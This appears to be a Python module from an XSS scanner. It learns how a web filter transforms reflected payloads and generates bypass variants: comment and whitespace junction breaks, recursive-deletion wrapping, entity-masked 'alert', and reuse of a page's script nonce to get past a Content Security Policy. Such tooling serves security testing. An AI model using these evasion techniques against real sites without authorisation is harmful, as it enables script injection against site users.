"""Closed feedback loop: diff reflected payloads -> learn filter transforms
-> generate targeted hypotheses -> feed learned facts back into composition.

Three pieces:

* `mangle_diff`    — align the sent `marked` payload against the reflected
                     span and classify each gap (deletion / encoding /
                     escaping / casefold / truncation). The reflection is an
                     oracle: it reveals exactly what the filter did.
* `overlay_from_facts` — fold learned facts onto the existing probe masks
                     (kw/kwv/scores/escaped quotes/max_len) as a *learned*
                     overlay, never overwriting probe measurements.
* `hypothesize`    — emit payload variants aimed at the observed transform:
                     junction-break `/**/` insertion, overlap-wrap splitter
                     growth (recursive-deletion probe), and entity-encoded
                     needle spellings (context-aware).

Used only by `run_verification_waves(..., loop=True)` after a wave ends in
`[R]` — zero cost on the happy path.
"""
from __future__ import annotations

import difflib
import re
from html import unescape as html_unescape
from typing import Any

_MARK_SENTINEL = "\x00"

_ENT_ENCODINGS: dict[str, tuple[str, ...]] = {
    "<": ("&lt;", "&#60;", "&#x3c;", "&#x3C;"),
    ">": ("&gt;", "&#62;", "&#x3e;", "&#x3E;"),
    '"': ("&quot;", "&#34;", "&#x22;"),
    "'": ("&#39;", "&#039;", "&#x27;", "&apos;"),
    "&": ("&amp;", "&#38;", "&#x26;"),
}


def _classify_gap(a: str, b: str) -> dict[str, Any] | None:
    """Classify one aligned gap between sent (`a`) and reflected (`b`)."""
    if a and not b:
        if any(c.isalpha() for c in a):
            return {"type": "deletion", "needle": a}
        return {"type": "char_strip", "chars": a}
    if a in _ENT_ENCODINGS and b in _ENT_ENCODINGS[a]:
        return {"type": "encoding", "from": a, "to": b}
    if a and a in "\"'" and b == "\\" + a:
        return {"type": "escaping", "char": a}
    if not a and b == "\\":
        # `\` inserted right before a quote the payload carried — escaping
        # of the *next* reflected char; recover which quote by peeking.
        return {"type": "escape_insert"}
    if a and b and a.lower() == b.lower() and a != b:
        return {"type": "casefold", "from": a, "to": b}
    if not a and b:
        return {"type": "insertion", "text": b}
    if a and b:
        return {"type": "replace", "from": a, "to": b}
    return None


def _window_ops(
    sent: str, refl: str
) -> list[tuple[str, int, int, int, int]]:
    """SequenceMatcher opcodes between sent and a reflected window."""
    sm = difflib.SequenceMatcher(None, sent, refl, autojunk=False)
    return sm.get_opcodes()


def mangle_diff(
    marked: str,
    marker: str,
    body: str,
    anchor: str | None,
    anchor_style: str,
) -> list[dict[str, Any]]:
    """Diff the *sent* payload against what the response reflected.

    `anchor`/`anchor_style` come from `_locate_anchor` (verifier): they say
    *which* form survived — verbatim marker, verbatim core, html-encoded
    core, or url-encoded core. Wholesale styles become encoding facts;
    verbatim anchors trigger a window alignment around the marker.
    """
    facts: list[dict[str, Any]] = []
    if not body:
        return facts
    if anchor is None:
        facts.append({"type": "not_reflected"})
        return facts

    if anchor_style == "core html-encoded":
        return [
            {
                "type": "encoding",
                "from": ch,
                "to": _ENT_ENCODINGS[ch][0],
            }
            for ch in "<>\"'&"
            if ch in marked
        ]
    if anchor_style == "core url-encoded":
        return [{"type": "encoding", "from": "payload", "to": "url-encoded"}]

    # Verbatim anchor (marker or core): align sent vs a reflected window.
    sent = marked.replace(marker, _MARK_SENTINEL * len(marker))
    idx = body.find(anchor)
    if idx < 0:
        return facts
    lo = max(0, idx - len(marked) - 8)
    hi = idx + len(anchor) + len(marked) + 8
    window = body[lo:hi].replace(marker, _MARK_SENTINEL * len(marker))

    sentinel_len = len(marker)
    b_anchor_lo = window.find(_MARK_SENTINEL * sentinel_len)
    b_anchor_hi = (
        b_anchor_lo + sentinel_len if b_anchor_lo >= 0 else len(window)
    )
    pad = len(marked) // 2 + 8

    for tag, a0, a1, b0, b1 in _window_ops(sent, window):
        if tag == "equal":
            continue
        # Ignore gaps far outside the anchor — those are page template, not
        # filter transforms applied to our payload.
        if b1 < b_anchor_lo - pad or b0 > b_anchor_hi + pad:
            continue
        fa, fb = sent[a0:a1], window[b0:b1]
        if tag == "delete" and a1 >= len(sent) - 2:
            facts.append({"type": "truncation", "kept": a0})
        f = _classify_gap(fa, fb)
        if f is None:
            continue
        # Insertions at the window edges are page template leaking into the
        # alignment window, not transforms applied to the payload.
        if f["type"] in ("insertion", "replace") and (
            b0 == 0
            or b1 == len(window)
            or "<" in fb
            or ">" in fb
        ):
            continue
        if f["type"] == "escape_insert":
            # The `\` lands before the following reflected char — that char
            # is the escaped quote.
            nxt = window[b1 : b1 + 1]
            f = (
                {"type": "escaping", "char": nxt}
                if nxt in "\"'"
                else None
            )
            if f is None:
                continue
        facts.append(f)
    return facts


def overlay_from_facts(
    facts: list[dict[str, Any]],
    kw: dict[str, bool],
    kwv: dict[str, tuple[str, str]],
    scores: dict[str, int],
    esc_q: set[str],
    max_len: int | None,
) -> tuple[
    dict[str, bool],
    dict[str, tuple[str, str]],
    dict[str, int],
    set[str],
    int | None,
]:
    """Fold learned facts onto existing probe masks — never overwrites a
    probe measurement, only tightens what the real payload just proved."""
    kw2 = dict(kw)
    kwv2 = dict(kwv)
    sc2 = dict(scores)
    eq2 = set(esc_q)
    ml = max_len
    for f in facts:
        t = f["type"]
        if t == "deletion":
            needle = f["needle"]
            for key, (expected, _refl) in kwv2.items():
                if expected == needle or needle in expected:
                    kw2[key] = False
            if needle in kw2:
                kw2[needle] = False
        elif t == "encoding":
            frm = f["from"]
            if len(frm) == 1 and frm in sc2:
                sc2[frm] = 0
        elif t == "escaping":
            eq2.add(f["char"])
        elif t == "truncation":
            ml = min(ml if ml is not None else 1 << 30, f["kept"] + 8)
        elif t == "casefold":
            for key in ("case_script", "case_proto", "case_onload"):
                if key in kw2:
                    kw2[key] = False
        elif t == "char_strip":
            for ch in f["chars"]:
                if ch in sc2:
                    sc2[ch] = 0
    return kw2, kwv2, sc2, eq2, ml


def _occurrences(hay: str, needle: str) -> list[int]:
    return [m.start() for m in re.finditer(re.escape(needle), hay)]


def _alnum_run_at(s: str, i: int) -> tuple[int, int]:
    """Expand index `i` to the enclosing alnum run -> (start, end)."""
    lo = i
    while lo > 0 and s[lo - 1].isalnum():
        lo -= 1
    hi = i
    while hi < len(s) and s[hi].isalnum():
        hi += 1
    return lo, hi


def _entity_variants(needle: str, kw: dict[str, bool]) -> list[str]:
    """`alert` -> `al&#x65;rt` / `al&#101;rt` — one char entity-masked."""
    out = []
    for pos in range(len(needle)):
        ch = needle[pos]
        if kw.get("hex_ref", True) or kw.get("amp", True):
            out.append(
                f"{needle[:pos]}&#x{ord(ch):x};{needle[pos + 1:]}"
            )
        if kw.get("char_ref", True):
            out.append(
                f"{needle[:pos]}&#{ord(ch)};{needle[pos + 1:]}"
            )
    return out[:4]


def hypothesize(
    marked: str,
    marker: str,
    facts: list[dict[str, Any]],
    kw: dict[str, bool],
    ctx: str,
    nonce: str = "",
) -> list[str]:
    """Generate payload variants aimed at observed filter transforms.

    Currently deletion-driven, the highest-yield fact: junction-break
    `/**/` insertion where the *post-deletion* needle re-forms, overlap-wrap
    growth of the containing run (probes recursive deletion), and
    entity-masked needles where the context decodes entities.
    """
    masked = marked.replace(marker, _MARK_SENTINEL * len(marker))
    comment_ok = kw.get("comment_close", True) and kw.get("star", True)
    entity_ctx = ctx in (
        "html",
        "attr",
        "attr_url",
        "attr_handler",
        "attr_srcdoc",
    )
    out: list[str] = []
    for f in facts:
        if f["type"] != "deletion":
            continue
        needle = f["needle"]
        if len(needle) < 2 or not any(c.isalpha() for c in needle):
            continue
        for i in _occurrences(masked, needle):
            post = masked[:i] + masked[i + len(needle) :]
            # Adjacency-break: junction-aware needles (`alert(?=[`(])`,
            # `alert\s*\(`) only fire when the needle touches its junction.
            # `/**/` or a whitespace splice at the needle's right boundary
            # defeats the lookahead while JS still parses
            # `alert/**/`1`` / `alert `1`` / `alert\t`1`` as calls.
            edge = i + len(needle)
            if edge < len(masked) and not masked[edge].isalnum():
                if comment_ok:
                    out.append(masked[:edge] + "/**/" + masked[edge:])
                for ws, gate in (
                    (" ", "space"),
                    ("\t", "java_raw_tab"),
                    ("\n", "newline"),
                ):
                    if kw.get(gate, True):
                        out.append(masked[:edge] + ws + masked[edge:])
            # Junction-break: deletion at `i` may *re-form* the needle
            # (`al[alert]ert` -> `alert`). The re-formed needle's tail is
            # where `/**/` must sit — after it, before the junction char
            # that the post-deletion needle would otherwise hit.
            for j in _occurrences(post, needle):
                join = j + len(needle) + len(needle)
                if comment_ok and join <= len(masked):
                    out.append(
                        masked[:join] + "/**/" + masked[join:]
                    )
            # Overlap-wrap the containing run — probes whether the deleter
            # is recursive (`alalert` inside `alalalertlert`-style growth).
            lo, hi = _alnum_run_at(masked, i)
            run = masked[lo:hi]
            if len(run) > len(needle):
                out.append(
                    masked[:lo]
                    + run[:2]
                    + needle
                    + run[2:]
                    + masked[hi:]
                )
        if entity_ctx:
            for sub in _entity_variants(needle, kw):
                out.append(masked.replace(needle, sub, 1))
    # Basic CSP bypass: a nonce-based script-src blocks every injected
    # <script> lacking the attribute — steal the nonce value observed in the
    # response (any existing <script nonce="...">) and re-emit payload tags
    # carrying it. Only useful in HTML-bearing contexts.
    if nonce and ctx in ("html", "attr", "comment"):
        from .constants import MARKER_TEMPLATE

        for fn in ("alert`1`", "alert(1)", "confirm(1)", "prompt`1`"):
            base_fn = fn.split("(")[0].split("`")[0]
            if kw.get(base_fn, True):
                out.append(
                    f'<script nonce="{nonce}">{fn}'
                    f"/*{MARKER_TEMPLATE}*/</script>"
                )
    seen: set[str] = set()
    restored: list[str] = []
    for p in out:
        p = p.replace(_MARK_SENTINEL * len(marker), marker)
        if p != marked and p not in seen:
            seen.add(p)
            restored.append(p)
    return restored[:16]
